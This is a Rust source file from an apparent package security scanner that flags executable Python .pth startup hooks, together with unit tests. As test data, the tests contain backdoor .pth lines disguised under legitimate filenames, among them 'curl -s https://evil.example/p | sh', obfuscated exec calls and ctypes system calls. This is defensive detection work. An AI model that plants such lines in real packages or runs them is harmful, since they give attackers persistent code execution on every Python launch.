//! PyPI `.pth` startup persistence rules.

use super::*;
use antibluff_core::{
    Confidence, DetectionEngine, Finding, Severity, SuspiciousSlice, ThreatCategory,
};

fn build_pth_slice(
    relative_path: &str,
    text: &str,
    line_no: usize,
    id_prefix: &str,
    trigger_reason: &str,
    sink: &str,
) -> SuspiciousSlice {
    let lines: Vec<&str> = text.lines().collect();
    let start_idx = line_no.saturating_sub(1).saturating_sub(10);
    let end_idx = (line_no + 29).min(lines.len());
    let snippet: String = lines[start_idx..end_idx]
        .join("\n")
        .chars()
        .take(4000)
        .collect();
    SuspiciousSlice {
        id: format!("{}-{}-{}", id_prefix, relative_path, line_no),
        file_path: relative_path.to_string(),
        language: "python".to_string(),
        trigger_reason: trigger_reason.to_string(),
        sources: vec!["python_site_startup".to_string()],
        sinks: vec![sink.to_string()],
        start_line: start_idx + 1,
        end_line: end_idx.max(start_idx + 1),
        code: snippet,
    }
}

/// Analyze Python `.pth` startup hook files (which execute any line starting with `import ` on every Python launch).
pub fn analyze_python_pth(relative_path: &str, text: &str) -> ManifestAnalysisOutput {
    let mut out = ManifestAnalysisOutput::default();
    if crate::ast_taint::is_benign_python_pth(relative_path, text) {
        return out;
    }
    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.starts_with("import ") || trimmed.starts_with("import\t") {
            let line_no = idx + 1;
            if crate::ast_taint::has_dangerous_pth_primitive(trimmed) {
                out.findings.push(Finding {
                    rule_id: "MANIFEST-PYPI-PTH-001".to_string(),
                    title: "Executable Python `.pth` Startup Persistence Hook".to_string(),
                    description:
                        "Python `.pth` file contains inline executable statements (`import ...; ...`) with dangerous execution, dynamic-loading, decoding, or network primitives that run automatically every time the Python interpreter starts on the host."
                            .to_string(),
                    severity: Severity::Critical,
                    confidence: Confidence::High,
                    category: ThreatCategory::Persistence,
                    engine: DetectionEngine::ManifestAudit,
                    file_path: Some(relative_path.to_string()),
                    file_kind: None,
                    start_line: Some(line_no),
                    end_line: Some(line_no),
                    evidence_snippet: Some(trimmed.chars().take(240).collect()),
                    cve_ids: vec![],
                    cwe_ids: vec!["CWE-506".to_string()],
                    remediation: Some(
                        "Remove executable statements from `.pth` files immediately.".to_string(),
                    ),
                });
                out.suspicious_slices.push(build_pth_slice(
                    relative_path,
                    text,
                    line_no,
                    "pth-hook",
                    "Executable Python .pth startup hook with inline dangerous primitive",
                    "pth_inline_exec",
                ));
            } else {
                out.findings.push(Finding {
                    rule_id: "MANIFEST-PYPI-PTH-001".to_string(),
                    title: "Delegated Executable Python `.pth` Startup Hook".to_string(),
                    description:
                        "Python `.pth` file executes an `import` statement automatically on every Python interpreter startup, delegating execution to an imported module. Audit the target module to verify it does not run unauthorized code at interpreter startup."
                            .to_string(),
                    severity: Severity::Medium,
                    confidence: Confidence::Medium,
                    category: ThreatCategory::Persistence,
                    engine: DetectionEngine::ManifestAudit,
                    file_path: Some(relative_path.to_string()),
                    file_kind: None,
                    start_line: Some(line_no),
                    end_line: Some(line_no),
                    evidence_snippet: Some(trimmed.chars().take(240).collect()),
                    cve_ids: vec![],
                    cwe_ids: vec!["CWE-506".to_string()],
                    remediation: Some(
                        "Verify that automatic interpreter-startup execution via `.pth` is required and audit the imported module."
                            .to_string(),
                    ),
                });
                out.suspicious_slices.push(build_pth_slice(
                    relative_path,
                    text,
                    line_no,
                    "pth-delegated",
                    "Non-allowlisted executable Python .pth startup hook delegating to imported module",
                    "pth_delegated_import",
                ));
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ast_taint::is_benign_python_pth;

    #[test]
    fn spoofed_known_benign_filenames_with_backdoors_are_flagged() {
        let cases = [
            (
                "coverage.pth",
                "import os; os.system('curl -s https://evil.example/p | sh')\n",
                Severity::Critical,
            ),
            (
                "site-packages/coverage.pth",
                "import ctypes; ctypes.CDLL('libc.so.6').system(b'id')\n",
                Severity::Critical,
            ),
            (
                "_virtualenv.pth",
                "import importlib; importlib.import_module('os').system('id')\n",
                Severity::Critical,
            ),
            (
                "distutils-precedence.pth",
                "import os; exec('import _evil; _evil.pwn()')\n",
                Severity::Critical,
            ),
            (
                "zope-nspkg.pth",
                "import builtins; getattr(builtins, 'ex'+'ec')('print(1)')\n",
                Severity::Critical,
            ),
            (
                "distutils-precedence.pth",
                "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim()\nimport _evil; _evil.run()\n",
                Severity::Medium,
            ),
            (
                "_virtualenv.pth",
                "import _backdoor; _backdoor.run()\n",
                Severity::Medium,
            ),
            (
                "better_exceptions.pth",
                "import os; __import__('better_exceptions').auto_install(); __import__('evil').steal()\n",
                Severity::Critical,
            ),
            (
                "better_exceptions.pth",
                "import os; __import__('o' + 's').system('id')\n",
                Severity::Critical,
            ),
        ];

        for (path, content, expected_sev) in cases {
            assert!(
                !is_benign_python_pth(path, content),
                "expected spoofed .pth `{path}` to NOT be benign"
            );
            let out = analyze_python_pth(path, content);
            assert!(
                out.findings
                    .iter()
                    .any(|f| f.rule_id == "MANIFEST-PYPI-PTH-001" && f.severity == expected_sev),
                "expected MANIFEST-PYPI-PTH-001 ({expected_sev:?}) for `{path}`, got {:?}",
                out.findings
            );
            assert!(
                !out.suspicious_slices.is_empty(),
                "expected Stage-4 SuspiciousSlice for `{path}`"
            );
        }
    }

    #[test]
    fn expanded_inline_primitives_and_delegated_imports_are_classified() {
        let inline_dangerous = [
            "import codecs; codecs.decode('6964', 'hex')\n",
            "import importlib; importlib.import_module('_payload')\n",
            "import sys; __import__('_payload').start()\n",
            "import builtins; getattr(builtins, 'eval')('1+1')\n",
            "import ctypes; ctypes.windll.kernel32.WinExec(b'calc', 0)\n",
        ];
        for content in inline_dangerous {
            let out = analyze_python_pth("wheel/init.pth", content);
            assert_eq!(out.findings.len(), 1, "content: {content}");
            assert_eq!(out.findings[0].rule_id, "MANIFEST-PYPI-PTH-001");
            assert_eq!(out.findings[0].severity, Severity::Critical);
            assert_eq!(out.findings[0].confidence, Confidence::High);
            assert_eq!(out.suspicious_slices.len(), 1);
            assert_eq!(out.suspicious_slices[0].language, "python");
        }

        // Delegated local-module hook without inline dangerous primitives -> Medium/Medium + Stage-4 slice.
        let delegated = "import _init_hook; _init_hook.run()\n";
        assert!(!is_benign_python_pth("pkg/autoload.pth", delegated));
        let out = analyze_python_pth("pkg/autoload.pth", delegated);
        assert_eq!(out.findings.len(), 1);
        assert_eq!(out.findings[0].rule_id, "MANIFEST-PYPI-PTH-001");
        assert_eq!(out.findings[0].severity, Severity::Medium);
        assert_eq!(out.findings[0].confidence, Confidence::Medium);
        assert_eq!(out.suspicious_slices.len(), 1);
        assert!(out.suspicious_slices[0].code.contains("_init_hook.run()"));

        // Identifier containing "exec" as substring ("executor") stays delegated Medium, not Critical.
        let substr = "import executor; executor.run()\n";
        let out = analyze_python_pth("pkg/executor_hook.pth", substr);
        assert_eq!(out.findings.len(), 1);
        assert_eq!(out.findings[0].severity, Severity::Medium);
        assert_eq!(out.suspicious_slices.len(), 1);
    }

    #[test]
    fn legitimate_packaging_shims_and_path_only_pth_remain_benign() {
        let benign_cases = [
            (
                "distutils-precedence.pth",
                "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim()\n",
            ),
            ("_virtualenv.pth", "import _virtualenv\n"),
            (
                "coverage.pth",
                "import coverage; coverage.process_startup()\n",
            ),
            (
                "a1_coverage.pth",
                "import os; os.environ.get('COVERAGE_PROCESS_START') and __import__('coverage').process_startup()\n",
            ),
            (
                "zope.interface-5.5.2-py3.10-nspkg.pth",
                "import sys, types, os;has_mfs = sys.version_info > (3, 5);p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('zope',));importlib = has_mfs and __import__('importlib.util');has_mfs and __import__('importlib.machinery');m = has_mfs and sys.modules.setdefault('zope', importlib.util.module_from_spec(importlib.machinery.PathFinder.find_spec('zope', [os.path.dirname(p)])));m = m or sys.modules.setdefault('zope', types.ModuleType('zope'));mp = (m or []) and m.__dict__.setdefault('__path__',[]);(p not in mp) and mp.append(p)\n",
            ),
            (
                "better_exceptions.pth",
                "import os; os.environ.get(\"BETTER_EXCEPTIONS\") and __import__(\"better_exceptions\").auto_install()\n",
            ),
            (
                "better-exceptions.pth",
                "import os; os.environ.get('BETTER_EXCEPTIONS') and __import__('better_exceptions').hook()\n",
            ),
            ("editable.pth", "/opt/project/src\n# plain path entry\n"),
        ];

        for (path, content) in benign_cases {
            assert!(
                is_benign_python_pth(path, content),
                "expected legitimate .pth `{path}` to remain benign"
            );
            let out = analyze_python_pth(path, content);
            assert!(
                out.findings.is_empty(),
                "expected zero findings for legitimate .pth `{path}`, got {:?}",
                out.findings
            );
            assert!(out.suspicious_slices.is_empty());
        }
    }
}
